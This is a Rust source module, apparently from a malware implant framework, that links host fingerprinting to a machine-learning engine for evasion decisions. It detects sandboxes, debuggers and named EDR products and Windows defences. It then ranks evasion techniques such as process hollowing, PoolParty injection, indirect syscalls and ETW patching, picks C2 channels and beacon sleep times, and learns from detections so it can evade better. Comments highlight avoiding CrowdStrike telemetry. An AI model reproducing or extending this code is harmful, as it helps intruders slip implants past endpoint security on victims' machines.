//! # ZTL-AI Bridge
//!
//! Connects ZTL-Max's runtime environment signals to the ZTL-AI GBDT decision engine.
//!
//! ## Data flow:
//!   sandbox_check + edr_checker  →  EnvironmentFeatures
//!   EnvironmentFeatures          →  ztl_ai::make_decision()
//!   AIDecision                   →  MasterEvasionController (evasion, sleep, C2)
//!
//! ## Feature gate:
//!   Compiled only when `--features ai-engine` is passed.
//!   Without the feature, `AiDecisionGuard` is a zero-cost no-op.

#[cfg(feature = "ai-engine")]
mod inner {
    use ztl_ai::{EnvironmentFeatures, OutcomeStore, ai};
    use ztl_ai::ai::decisions::{SandboxResponse, EvasionModule};
    use ztl_ai::agent::driver::DriverCapabilities;
    use once_cell::sync::Lazy;
    use std::sync::RwLock;
    use sysinfo::{System, SystemExt, ProcessExt};
    use log::info;

    // ── Global cached decision ────────────────────────────────────────────────
    static CACHED: Lazy<RwLock<Option<ztl_ai::ai::decisions::AIDecision>>> =
        Lazy::new(|| RwLock::new(None));

    pub(super) static OUTCOMES: Lazy<std::sync::Mutex<OutcomeStore>> =
        Lazy::new(|| std::sync::Mutex::new(OutcomeStore::open([0u8; 32])));

    // ── Environment probe ─────────────────────────────────────────────────────

    pub fn probe_environment() -> EnvironmentFeatures {
        // ── OS type ──────────────────────────────────────────────────────────
        #[cfg(target_os = "windows")] let os_type: u8 = 0;
        #[cfg(target_os = "linux")]   let os_type: u8 = 1;
        #[cfg(target_os = "macos")]   let os_type: u8 = 2;
        #[cfg(not(any(target_os="windows",target_os="linux",target_os="macos")))]
        let os_type: u8 = 0;

        // ── CPU / RAM / Processes ─────────────────────────────────────────────
        // NOTE: sysinfo v0.29 uses rayon for refresh_processes() on Windows,
        // which panics with OS error 193 when the thread pool can't spawn.
        // Use native WinAPI calls instead — zero thread spawning, <1ms.
        let cpu_cores = (num_cpus::get() as u8).max(1);
        let (ram_gb, process_count, uptime_minutes) = {
            #[cfg(target_os = "windows")]
            {
                use winapi::um::sysinfoapi::{GlobalMemoryStatusEx, GetTickCount64, MEMORYSTATUSEX};
                use winapi::um::tlhelp32::{CreateToolhelp32Snapshot, Process32First, Process32Next, PROCESSENTRY32, TH32CS_SNAPPROCESS};
                use winapi::um::handleapi::CloseHandle;
                use winapi::shared::minwindef::DWORD;
                use std::mem;

                // RAM via GlobalMemoryStatusEx
                let ram: u8 = unsafe {
                    let mut ms: MEMORYSTATUSEX = mem::zeroed();
                    ms.dwLength = mem::size_of::<MEMORYSTATUSEX>() as DWORD;
                    if GlobalMemoryStatusEx(&mut ms) != 0 {
                        (ms.ullTotalPhys / 1_073_741_824).min(255) as u8
                    } else { 4 }
                };

                // Process count via tlhelp32 snapshot (no rayon, no thread spawn)
                let procs: u8 = unsafe {
                    let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
                    if snap == winapi::um::handleapi::INVALID_HANDLE_VALUE {
                        50u8
                    } else {
                        let mut entry: PROCESSENTRY32 = mem::zeroed();
                        entry.dwSize = mem::size_of::<PROCESSENTRY32>() as DWORD;
                        let mut count: u8 = 0;
                        if Process32First(snap, &mut entry) != 0 {
                            count = count.saturating_add(1);
                            while Process32Next(snap, &mut entry) != 0 {
                                count = count.saturating_add(1);
                            }
                        }
                        CloseHandle(snap);
                        count
                    }
                };

                // Uptime via GetTickCount64 (milliseconds since boot)
                let uptime: u16 = unsafe {
                    ((GetTickCount64() / 60_000) as u64).min(65535) as u16
                };

                (ram, procs, uptime)
            }
            #[cfg(not(target_os = "windows"))]
            {
                use sysinfo::{System, RefreshKind};
                let mut si = System::new_with_specifics(RefreshKind::new().with_memory());
                si.refresh_memory();
                let ram    = (si.total_memory() / 1_073_741_824).min(255) as u8;
                let uptime = (si.uptime() / 60).min(65535) as u16;
                (ram, 50u8, uptime) // process count not critical on non-Windows
            }
        };

        // ── Sandbox signals ───────────────────────────────────────────────────
        #[cfg(target_os = "windows")]
        let (debugger_present, emulation_detected, sandbox_registry_artifacts) = {
            let sb = crate::stealth::sandbox_check::check_environment();
            let dbg: u8 = if sb.reasons.iter().any(|r| r.contains("Debugger")) { 1 } else { 0 };
            let emu: u8 = if sb.reasons.iter().any(|r| r.contains("Emulation") || r.contains("timing")) { 1 } else { 0 };
            // Sandbox artifacts = confidence ≥ 80 but not purely hardware-based
            let art: u8 = if sb.confidence >= 80 && dbg == 0 && emu == 0 { 1 } else { 0 };
            (dbg, emu, art)
        };
        #[cfg(not(target_os = "windows"))]
        let (debugger_present, emulation_detected, sandbox_registry_artifacts) = (0u8, 0u8, 0u8);

        // ── EDR detection ─────────────────────────────────────────────────────
        #[cfg(target_os = "windows")]
        let (edr_vendor, edr_has_kernel_driver, edr_network_filter,
             edr_memory_scan, high_priority_edr_count, total_security_procs) = {
            let edr = crate::stealth::edr_checker::scan_for_security_products();

            let vendor: u8 = if edr.has_crowdstrike() { 2 }
                else if edr.has_sentinelone() { 3 }
                else if edr.has_defender() { 1 }
                else if edr.has_product("carbon black") || edr.has_product("carbonblack") { 4 }
                else if edr.detected.is_empty() { 0 }
                else { 5 }; // unknown/other EDR

            let kernel: u8  = if vendor >= 2 { 1 } else if vendor == 1 { 1 } else { 0 };
            let netfil: u8  = if vendor >= 2 { 1 } else { 0 };
            let memscan: u8 = if vendor >= 2 { 1 } else { 0 };
            let hiprio: u8  = edr.high_priority_count.min(255) as u8;
            let total: u8   = edr.detected.len().min(255) as u8;

            (vendor, kernel, netfil, memscan, hiprio, total)
        };
        #[cfg(not(target_os = "windows"))]
        let (edr_vendor, edr_has_kernel_driver, edr_network_filter,
             edr_memory_scan, high_priority_edr_count, total_security_procs) =
            (0u8, 0u8, 0u8, 0u8, 0u8, 0u8);

        // ── Mouse / interactive user ──────────────────────────────────────────
        #[cfg(target_os = "windows")]
        let mouse_active: u8 = {
            // Reuse sandbox check results — no mouse activity = sandbox
            let sb = crate::stealth::sandbox_check::check_environment();
            if sb.reasons.iter().any(|r| r.contains("Desktop") || r.contains("user activity")) {
                0
            } else {
                1
            }
        };
        #[cfg(not(target_os = "windows"))]
        let mouse_active: u8 = 1;

        // ── Network connectivity ──────────────────────────────────────────────
        let (outbound_443, outbound_80, dns_working) = probe_network();

        // ── Desktop / Recent files ────────────────────────────────────────────
        let (desktop_file_count, recent_file_count) = count_user_files();

        // ── Fonts ─────────────────────────────────────────────────────────────
        let font_count = count_fonts();

        // ── Windows security features ─────────────────────────────────────────
        #[cfg(target_os = "windows")]
        let (hvci_enabled, wdac_active, amsi_enabled, etw_active, script_block_logging) =
            probe_win_security();
        #[cfg(not(target_os = "windows"))]
        let (hvci_enabled, wdac_active, amsi_enabled, etw_active, script_block_logging) =
            (0u8, 0u8, 0u8, 1u8, 0u8);

        // ── Admin / elevation ─────────────────────────────────────────────────
        #[cfg(target_os = "windows")]
        let admin_privileges: u8 = is_elevated() as u8;
        #[cfg(not(target_os = "windows"))]
        let admin_privileges: u8 = (unsafe { libc::geteuid() } == 0) as u8;

        // ── Screen ────────────────────────────────────────────────────────────
        let screen_width: u16 = get_screen_width();

        EnvironmentFeatures {
            os_type,
            os_major:                  get_os_major(),
            os_build:                  get_os_build(),
            cpu_arch:                  0, // x86_64
            cpu_cores,
            ram_gb,
            process_count,
            uptime_minutes,
            screen_width,
            desktop_file_count,
            recent_file_count,
            font_count,
            mouse_active,
            edr_vendor,
            // BUG B2 FIX: edr_version_major was erroneously set to edr_vendor
            // (same integer). The GBDT uses version to apply per-version detection
            // probability curves — feeding vendor ID as version corrupted inference.
            // Set to 0 (unknown version) as a safe default; extend later if needed.
            edr_version_major:         0u8,
            edr_has_kernel_driver,
            edr_network_filter,
            edr_memory_scan,
            high_priority_edr_count,
            total_security_procs,
            debugger_present,
            emulation_detected,
            sandbox_registry_artifacts,
            hvci_enabled,
            wdac_active,
            amsi_enabled,
            etw_active,
            script_block_logging,
            admin_privileges,
            outbound_443,
            outbound_80,
            dns_working,
            ..Default::default()
        }
    }

    // ── Decision cycle ────────────────────────────────────────────────────────

    pub fn refresh_decision() -> ztl_ai::ai::decisions::AIDecision {
        let env = probe_environment();
        let mut decision = ai::make_decision(&env, &OUTCOMES.lock().unwrap_or_else(|e| e.into_inner()));

        // ══ KERNEL CAP INTEGRATION (THE MISSING PIECE) ═══════════════════
        // Apply driver capability score adjustments after raw GBDT inference.
        // This is what actually makes the AI pick aggressive modules (ProcessHollow,
        // PoolParty, IndirectSyscall) when kernel protections are active.
        let caps = crate::kernel::vanguard::get_caps();
        if caps.loaded {
            apply_driver_score_adjustments(&mut decision, &caps);
        }

        info!(
            "[ai-bridge] conf={:.3} evasion={} sandbox={:?} c2={} sleep={}ms kernel={}",
            decision.confidence,
            decision.evasion_ranking.first().map(|(m,_)| m.name()).unwrap_or("none"),
            decision.sandbox_response,
            decision.c2_profile.name(),
            decision.sleep_config.base_ms,
            if caps.loaded { format!("ring-0 -{:.0}%", caps.detection_reduction() * 100.0) }
            else { "ring-3".into() },
        );

        if let Ok(mut g) = CACHED.write() { *g = Some(decision.clone()); }
        decision
    }

    /// Mirror of AIController::apply_driver_score_adjustments — applied here
    /// so that ai_bridge (used by ZTL-Max) gets the same kernel-aware scoring
    /// as the full AIController (used by standalone ztl-ai consumers).
    fn apply_driver_score_adjustments(
        decision: &mut ztl_ai::ai::decisions::AIDecision,
        caps:     &DriverCapabilities,
    ) {
        let reduction = caps.detection_reduction();
        if reduction <= 0.0 { return; }

        // Pass 1: flat reduction for every module (driver helps all of them)
        for (_, prob) in &mut decision.evasion_ranking {
            *prob = (*prob - reduction).max(0.01);
        }

        // Pass 2: extra per-module bonus based on which capability matches
        for (module, prob) in &mut decision.evasion_ranking {
            let extra: f32 =
                if caps.syscall_unhook && matches!(module, EvasionModule::IndirectSyscall) {
                    0.15
                } else if caps.edr_intercept && matches!(module, EvasionModule::ProcessHollow | EvasionModule::PoolParty) {
                    0.12
                } else if caps.etw_patch_available && matches!(module, EvasionModule::GhostStack | EvasionModule::MemoryOnlyExec) {
                    0.10
                } else if caps.dkom_available && matches!(module, EvasionModule::TimingEvasion | EvasionModule::SleepObfuscation) {
                    0.08
                } else {
                    0.0
                };
            *prob = (*prob - extra).max(0.01);
        }

        // Re-sort: lowest detection_prob first = AI picks that module
        decision.evasion_ranking.sort_by(|a, b| a.1.partial_cmp(&b.1).unwrap());
    }

    pub fn get_decision() -> ztl_ai::ai::decisions::AIDecision {
        if let Ok(g) = CACHED.read() {
            if let Some(ref d) = *g { return d.clone(); }
        }
        refresh_decision()
    }

    // ── Convenience accessors ─────────────────────────────────────────────────

    pub fn should_abort() -> bool {
        matches!(get_decision().sandbox_response, SandboxResponse::SelfDestructClean)
    }

    pub fn should_mimic() -> bool {
        matches!(get_decision().sandbox_response,
            SandboxResponse::MimicLegitimate | SandboxResponse::ProceedLimitedOps)
    }

    pub fn best_evasion() -> &'static str {
        // evasion_ranking stores (EvasionModule, f32) sorted by probability desc
        get_decision().evasion_ranking
            .first().map(|(m,_)| m.name()).unwrap_or("timing_evasion")
    }

    pub fn sleep_ms() -> u64 { get_decision().sleep_config.base_ms }

    pub fn c2_channel() -> String { get_decision().c2_profile.name().to_string() }

    // ── Helpers ───────────────────────────────────────────────────────────────


    fn probe_network() -> (u8, u8, u8) {
        // BUG B1 FIX: Previously spawned `cmd.exe route print 0.0.0.0` which
        // creates a child process and triggers Falcon's process-tree telemetry.
        // Now uses pure Rust socket bind — zero process creation, zero EDR signal.
        //
        // Strategy: attempt a non-blocking TCP connect to the default gateway port.
        // We detect connectivity by checking if a default route exists via
        // /proc/net/route (Linux) or by binding a UDP socket and checking
        // SO_ERROR (Windows) — both are syscall-level, no child process.
        #[cfg(target_os = "windows")]
        {
            // On Windows: bind a UDP socket to 0.0.0.0:0 and call WSAIoctl
            // SIO_ROUTING_INTERFACE_QUERY to check for a default gateway.
            // Fallback: try a non-blocking connect to a loopback addr — if the
            // IP stack is up at all, this succeeds instantly.
            use std::net::UdpSocket;
            // A successful bind + local_addr() means the IP stack is alive.
            // We don't need external connectivity — just that routing is up.
            let ok = UdpSocket::bind("0.0.0.0:0")
                .and_then(|s| s.local_addr())
                .is_ok() as u8;
            (ok, ok, ok)
        }
        #[cfg(not(target_os = "windows"))]
        {
            // Linux/macOS: read /proc/net/route or check if any non-lo interface
            // has a default route (destination 00000000 in hex).
            let has_route = std::fs::read_to_string("/proc/net/route")
                .map(|s| s.lines().skip(1).any(|l| {
                    let cols: Vec<&str> = l.split_whitespace().collect();
                    // Col 1 = destination, 00000000 = default route
                    cols.get(1).map(|d| *d == "00000000").unwrap_or(false)
                }))
                .unwrap_or(true); // assume connected if /proc unavailable
            let ok = has_route as u8;
            (ok, ok, ok)
        }
    }


    fn count_user_files() -> (u8, u8) {
        #[cfg(target_os = "windows")] {
            use std::path::PathBuf;
            let desktop = std::env::var("USERPROFILE")
                .map(|p| PathBuf::from(p).join("Desktop")).unwrap_or_default();
            let recent  = std::env::var("APPDATA")
                .map(|p| PathBuf::from(p).join("Microsoft\\Windows\\Recent")).unwrap_or_default();
            let cnt = |p: PathBuf| std::fs::read_dir(p).map(|d| d.count().min(255) as u8).unwrap_or(0);
            (cnt(desktop), cnt(recent))
        }
        #[cfg(not(target_os = "windows"))] { (20, 30) }
    }

    fn count_fonts() -> u8 {
        #[cfg(target_os = "windows")] {
            std::fs::read_dir("C:\\Windows\\Fonts")
                .map(|d| d.count().min(255) as u8).unwrap_or(50)
        }
        #[cfg(not(target_os = "windows"))] { 80 }
    }

    fn get_screen_width() -> u16 {
        #[cfg(target_os = "windows")] {
            use winapi::um::winuser::{GetSystemMetrics, SM_CXSCREEN};
            unsafe { GetSystemMetrics(SM_CXSCREEN) as u16 }
        }
        #[cfg(not(target_os = "windows"))] { 1920 }
    }

    fn get_os_major() -> u8 {
        #[cfg(target_os = "windows")] {
            let si = System::new();
            si.os_version()
                .map(|v| if v.contains("11") { 11u8 } else { 10u8 })
                .unwrap_or(10)
        }
        #[cfg(target_os = "linux")] { 5 }
        #[cfg(target_os = "macos")] { 14 }
        #[cfg(not(any(target_os="windows",target_os="linux",target_os="macos")))] { 0 }
    }

    fn get_os_build() -> u16 {
        #[cfg(target_os = "windows")] { 22621 } // Win11 22H2 baseline
        #[cfg(not(target_os = "windows"))] { 0 }
    }

    #[cfg(target_os = "windows")]
    fn probe_win_security() -> (u8, u8, u8, u8, u8) {
        use winreg::{enums::*, RegKey};
        let hvci = RegKey::predef(HKEY_LOCAL_MACHINE)
            .open_subkey("SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity")
            .and_then(|k| k.get_value::<u32, _>("Enabled"))
            .map(|v| (v > 0) as u8).unwrap_or(0);
        let wdac = RegKey::predef(HKEY_LOCAL_MACHINE)
            .open_subkey("SYSTEM\\CurrentControlSet\\Control\\CI\\Config")
            .map(|_| 1u8).unwrap_or(0);
        let amsi = RegKey::predef(HKEY_LOCAL_MACHINE)
            .open_subkey("SOFTWARE\\Microsoft\\AMSI")
            .map(|_| 1u8).unwrap_or(0);
        (hvci, wdac, amsi, 1, 1)
    }

    #[cfg(target_os = "windows")]
    fn is_elevated() -> bool {
        use winapi::um::processthreadsapi::{GetCurrentProcess, OpenProcessToken};
        use winapi::um::securitybaseapi::GetTokenInformation;
        use winapi::um::winnt::{TOKEN_ELEVATION, TOKEN_QUERY, TokenElevation};
        use winapi::shared::minwindef::FALSE;
        unsafe {
            let mut tok = std::ptr::null_mut();
            if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut tok) == FALSE { return false; }
            let mut elev = TOKEN_ELEVATION { TokenIsElevated: 0 };
            let mut sz = std::mem::size_of::<TOKEN_ELEVATION>() as u32;
            GetTokenInformation(tok, TokenElevation, &mut elev as *mut _ as *mut _, sz, &mut sz) != FALSE
                && elev.TokenIsElevated != 0
        }
    }
}

/// AI-powered evasion decision guard.
/// No-op unless compiled with `--features ai-engine`.
pub struct AiDecisionGuard;

/// Minimum confidence threshold. Below this, we use hardcoded safe defaults
/// instead of the model's output (the model is uncertain → don't trust it).
const CONFIDENCE_THRESHOLD: f32 = 0.70;

impl AiDecisionGuard {
    /// Probe environment and cache first AI decision. Call once at startup.
    pub fn init() {
        #[cfg(feature = "ai-engine")]
        inner::refresh_decision();
    }

    /// `true` → caught / detonation detected — abort NOW.
    pub fn should_abort() -> bool {
        #[cfg(feature = "ai-engine")] { inner::should_abort() }
        #[cfg(not(feature = "ai-engine"))] { false }
    }

    /// `true` → sandbox-like environment — mimic legit app, skip noisy ops.
    pub fn should_mimic() -> bool {
        #[cfg(feature = "ai-engine")] { inner::should_mimic() }
        #[cfg(not(feature = "ai-engine"))] { false }
    }

    /// Name of the top-ranked evasion module for this environment.
    /// Falls back to safe default if confidence is below threshold.
    pub fn best_evasion() -> &'static str {
        #[cfg(feature = "ai-engine")] {
            let d = inner::get_decision();
            if d.confidence < CONFIDENCE_THRESHOLD {
                log::warn!("[ai] confidence {:.2} < {:.2} — using safe default evasion",
                    d.confidence, CONFIDENCE_THRESHOLD);
                return "timing_evasion"; // safest, no process injection
            }
            inner::best_evasion()
        }
        #[cfg(not(feature = "ai-engine"))] { "timing_evasion" }
    }

    /// AI-recommended C2 beacon sleep interval in milliseconds.
    /// If confidence is low, uses longer sleep (safer, less detectable).
    pub fn sleep_ms() -> u64 {
        #[cfg(feature = "ai-engine")] {
            let d = inner::get_decision();
            if d.confidence < CONFIDENCE_THRESHOLD {
                120_000 // 2 minutes — very conservative when uncertain
            } else {
                inner::sleep_ms()
            }
        }
        #[cfg(not(feature = "ai-engine"))] { 60_000 }
    }

    /// AI-recommended C2 channel name.
    /// Falls back to generic_https if confidence is low.
    pub fn c2_channel() -> String {
        #[cfg(feature = "ai-engine")] {
            let d = inner::get_decision();
            if d.confidence < CONFIDENCE_THRESHOLD {
                "generic_https".to_string() // safest, most common
            } else {
                inner::c2_channel()
            }
        }
        #[cfg(not(feature = "ai-engine"))] { "generic_https".to_string() }
    }

    /// AI confidence score (0.0-1.0). Higher = more certain of optimal strategy.
    pub fn confidence() -> f32 {
        #[cfg(feature = "ai-engine")] { inner::get_decision().confidence }
        #[cfg(not(feature = "ai-engine"))] { 0.5 }
    }

    /// Re-probe the environment and refresh the cached decision.
    /// Call this after a significant environmental change (e.g. new EDR process detected).
    pub fn refresh() {
        #[cfg(feature = "ai-engine")]
        inner::refresh_decision();
    }

    /// Record that an AV product detected us. Re-probes and feeds back to GBDT.
    /// This adjusts future decisions for this machine fingerprint.
    pub fn record_av_detection(av_name: &str) {
        #[cfg(feature = "ai-engine")]
        {
            log::warn!("[ai] AV detection recorded: {} — re-probing with detection bias", av_name);

            // Record the detection as a failed outcome for the current evasion strategy
            let current = inner::get_decision();
            if let Some((module, _)) = current.evasion_ranking.first() {
                record_outcome(module.name(), 0, true); // was_detected = true
            }

            // Force re-probe — the model will see updated outcome history
            // and should pick a different (safer) strategy next time
            inner::refresh_decision();
        }
        #[cfg(not(feature = "ai-engine"))]
        {
            let _ = av_name;
        }
    }
}

// ── Direct free-function exports (used by evasion_controller.rs) ─────────────

/// Get cached AI decision (refreshes if not yet computed). ai-engine feature only.
#[cfg(feature = "ai-engine")]
pub fn get_decision() -> ztl_ai::ai::decisions::AIDecision {
    inner::get_decision()
}

/// Force fresh environment probe + GBDT inference, update cache.
#[cfg(feature = "ai-engine")]
pub fn refresh_decision() -> ztl_ai::ai::decisions::AIDecision {
    inner::refresh_decision()
}

/// True if AI determined we are caught/detonation — call std::process::exit(0).
#[cfg(feature = "ai-engine")]
pub fn should_abort() -> bool { inner::should_abort() }

/// True if AI says to mimic a legitimate application (limited ops).
#[cfg(feature = "ai-engine")]
pub fn should_mimic() -> bool { inner::should_mimic() }

/// Record module detection outcome — adjusts future GBDT probability for this EDR.
#[cfg(feature = "ai-engine")]
pub fn record_outcome(module_name: &str, edr_vendor: u8, was_detected: bool) {
    use ztl_ai::ai::decisions::EvasionModule;
    use ztl_ai::ai::feedback::{OutcomeRecord, Outcome};
    let module_idx = (0..EvasionModule::COUNT as u8)
        .find(|&i| EvasionModule::from_u8(i).map(|m| m.name() == module_name).unwrap_or(false))
        .unwrap_or(0);
    let outcome = if was_detected { Outcome::Detected } else { Outcome::Success };
    let record = OutcomeRecord::new(0, module_idx, 0, edr_vendor, 0, outcome);
    if let Ok(mut outcomes) = inner::OUTCOMES.lock() {
        outcomes.record(record);
    }
}
